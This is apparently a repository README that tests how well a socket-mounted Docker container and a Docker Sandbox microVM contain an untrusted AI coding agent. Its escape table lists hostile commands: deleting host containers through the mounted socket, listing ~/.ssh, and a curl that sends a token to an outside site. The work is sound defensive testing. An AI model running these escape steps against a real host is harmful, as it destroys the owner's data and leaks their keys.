# Sandbox escape test: normal Docker container vs Docker Sandboxes (sbx)

I tried to break out of two "boxes" and wrote down what happened.

- **Box 1, the weak setup:** a normal Docker container with the Docker socket mounted.
- **Box 2, the strong setup:** a Docker Sandbox (`sbx`) started with my own kit.

**Result:** from inside box 1, I deleted a container on my real machine with one command. From inside box 2, every escape attempt was blocked, and normal work (installing packages, `docker compose`) still worked.

---

## What's in this repo

| File | What it is |
|---|---|
| `Dockerfile` | The weak-agent image: Node 22, Claude Code and the `docker` command |
| `compose.yaml` | A tiny compose file (one nginx service) to test `docker compose` inside the sandbox |
| `escape-kit/escape-kit.yaml` | My sbx kit: an allow list with only the package registries and GitHub, plus a fake token |

## My setup

- Windows 11, Docker Desktop
- sbx v0.57.0, with Windows Hypervisor Platform turned on
- Global sbx network policy: **Locked Down** (deny-all), so the kit is the only list of allowed sites

---

## Box 1: the weak setup (normal container + Docker socket)

### How I built it

```Dockerfile
FROM node:22-slim
RUN npm install -g @anthropic-ai/claude-code
COPY --from=docker:cli /usr/local/bin/docker /usr/local/bin/docker
```

- `node:22-slim`: a small Linux with Node. Claude Code works on it with no extra setup, and the version is pinned.
- `npm install -g`: installs Claude Code as a tool for the whole system.
- `COPY --from=docker:cli`: takes only the `docker` program (the client) from Docker's official image. There's no engine inside the box.

```
docker build -t weak-agent .
```

Two "victim" containers to attack, started on my real Docker:

```
docker run -d --name victim1 nginx:alpine
docker run -d --name victim2 nginx:alpine
```

### Test A: without the socket

```
docker run -it --rm weak-agent bash
docker ps
```

Result: `failed to connect to the docker API at unix:///var/run/docker.sock ... no such file or directory`

The `docker` command is only a messenger. Inside this box there's no engine to talk to, so it can't do anything. **This box is safe.**

### Test B: with the socket

```
docker run -it --rm -v /var/run/docker.sock:/var/run/docker.sock weak-agent bash
docker ps
docker stop victim1
docker rm victim1
```

Result: `docker ps` listed `victim1`, `victim2` and the box itself. `docker stop` and `docker rm` worked. **victim1 was deleted from my real machine, from inside the box.**

`-v A:B` connects A from my machine into the box at B. It's a link, not a copy. Here A is the Docker socket, the door to my real Docker engine. So the box could control **all** of my Docker.

**The only difference between a safe box and a dangerous one was this one `-v` flag.**

### Why this is so dangerous

Whoever can talk to the Docker engine can start a new container with my whole disk mounted inside it (`-v /:/host`). The engine runs as root, so it obeys. That means access to my files, my `.ssh` keys and my other projects. **Mounting the socket is almost the same as giving root on the machine**, even if the container itself runs as a normal user.

> Note: I ran these commands by hand instead of asking Claude Code to run them, because Claude Code needs a paid account. This doesn't change the result: the danger comes from the socket, not from the agent. An agent with the same access can type the same commands.

---

## Box 2: the strong setup (sbx + my kit)

### What sbx is

sbx runs each sandbox in a **microVM**: a tiny virtual machine with **its own kernel and its own Docker engine**.

- A normal container shares the host's kernel and, with the socket, the host's Docker. Think of flats in one building, sharing the same foundation.
- A microVM has its own foundation. Think of a separate small house.

### My kit (`escape-kit/escape-kit.yaml`)

```yaml
# syntax=docker/sandbox-kit:3
schemaVersion: "3"
kind: mixin
displayName: Escape test kit
description: Only package registries and GitHub, plus a fake token

capabilities:
  - type: com.docker.sandbox/network-policy@1
    config:
      runtime:
        allow:
          - registry.npmjs.org
          - repo.packagist.org
          - github.com
          - fake-api.example.com

  - type: com.docker.sandbox/credential@1
    config:
      service: fake-service
      phase: runtime
      apiKey:
        name: FAKE_TOKEN
        proxyManaged: true
        inject:
          - domain: fake-api.example.com
            header: Authorization
            format: "Bearer %s"
```

**Part 1: network allow list.** Only these sites can be reached:
- `registry.npmjs.org`: npm packages (Node)
- `repo.packagist.org`: Composer packages (PHP / Laravel)
- `github.com`: git
- `fake-api.example.com`: the only site the fake token may go to

Everything else is blocked.

**Part 2: the fake token.** The token is saved on my Windows, **outside** the sandbox:

```
sbx secret set fake-service      # value: FAKE-TOKEN-1234
```

- `service: fake-service` is the label the real token is saved under.
- `name: FAKE_TOKEN` is the variable the sandbox can see. It only holds the placeholder `proxy-managed`.
- `proxyManaged: true` keeps the real token outside the sandbox.
- `inject` tells the proxy where to add it: when a request goes to `fake-api.example.com`, the proxy swaps the placeholder in the `Authorization` header for the real token, on the way out.

The token is fake on purpose. If it ever leaks, I've found a hole in the wall and lost nothing.

### Making the kit the only allow list

My first sbx setup used the **Balanced** preset: about 197 common dev sites are allowed for **all** sandboxes. A kit of `kind: mixin` **adds** rules on top. It doesn't remove the others. So at first my sandbox could reach far more than my 4 sites. (An `example.com` rule I had added by hand earlier also applied to every sandbox.)

To fix this:

```
sbx policy ls --wide --created-via added      # find hand-made rules and their RULE_ID
sbx policy rm network --id <RULE_ID>          # remove the example.com rule
sbx policy reset                              # then choose 3: Locked Down
```

After the reset, `sbx policy ls` showed:

```
kit            sandbox:kit-test   network: 4 allow
default-deny-all   all            network: deny when no rule decides
local-policy       all            filesystem only (no network rules)
```

Now the kit is the only source of allowed sites, and it's written in a file in this repo instead of 197 hidden defaults.

### Start the sandbox with the kit

```
sbx run --name kit-test --kit ./escape-kit shell .
```

sbx asks me to approve the kit using `fake-service` for `fake-api.example.com`. A kit could be written by anyone, so a person has to say yes once.

---

## The escape attempts

| # | Attack | Weak box (socket mounted) | sbx + kit | Why sbx blocked it |
|---|---|---|---|---|
| 1 | List my real containers (`docker ps`) | ✅ Saw victim1, victim2 | ❌ Empty list | The sandbox has its own Docker engine and can't see mine |
| 2 | Kill a real container (`docker stop victim2`) | ✅ `docker rm victim1` worked | ❌ `No such container` | Same: victim2 doesn't exist in the sandbox's engine |
| 3 | Read my SSH keys (`ls ~/.ssh`) | Reachable: through the socket, start a new container with my disk mounted | ❌ `No such file or directory` | The sandbox only sees the one folder I shared. Its home folder isn't mine |
| 4 | Read the token (`echo $FAKE_TOKEN`) | Would print the real value if passed with `-e` | ❌ Printed `proxy-managed` | `proxyManaged: true`: the real token never enters the sandbox |
| 5 | Leak the token to a blocked site (`curl -H "Authorization: Bearer $FAKE_TOKEN" https://www.bbc.com`) | Nothing stops it | ❌ `403 Forbidden` | Not on the allow list. And even if it were, it only carries `proxy-managed` |
| 6 | Reach a site not in the kit (`curl -I https://pypi.org`, `https://example.com`) | ✅ Open internet | ❌ `403 Forbidden` | Locked Down base + kit allow list |

### Things that should still work

| Check | Result | Why |
|---|---|---|
| Reach an allowed site (`curl -I https://registry.npmjs.org`) | ✅ `HTTP/2 200` from npm's real server | It's in the kit |
| Run `docker compose up -d` with `compose.yaml` inside the sandbox | ✅ The `web` container ran | The sandbox has its own private Docker engine |

Side note on compose: `nginx:alpine` had to be downloaded again inside the sandbox, even though my Windows Docker already had it. That's because nothing is shared, not even images. And `web` didn't show up in `docker ps` on Windows. Each side only sees its own containers.

### How to read the curl output

- **Allowed:** `200 Connection established`, then a second answer from the real server (for example `HTTP/2 200`, `server: cloudflare`).
- **Blocked:** `200 OK`, then `403 Forbidden` with `text/plain`. That's the sbx proxy saying no. The request never left my machine.

Always look at the **last** status line.

---

## What I learned

1. **The Docker socket is a master key.** One `-v` flag turned a safe box into full control of my machine's Docker.
2. **A container is not a strong wall for an untrusted agent.** A microVM with its own kernel and its own Docker engine is.
3. **Allow lists beat block lists.** sbx blocks everything and lets through only a short list, so a harmless-looking site is blocked too unless I allowed it.
4. **Keep secrets outside the box.** With a proxy-managed token, the agent can use the token for one site without ever seeing it.
5. **Rules should live in a file, not in my terminal history.** Rules I typed by hand (`sbx policy allow`) applied to every sandbox and surprised me later. The kit is written down, can be reviewed and is in git.
6. **Read `--help`.** I found the exact commands (`--wide`, `--created-via`, `rm network --id`) in the CLI's own help, not by guessing.

## Clean up / reset

```
docker stop victim2 && docker rm victim2
sbx stop kit-test && sbx rm kit-test
sbx policy reset            # choose 2 (Balanced) to get normal dev sites back for other sandboxes
```
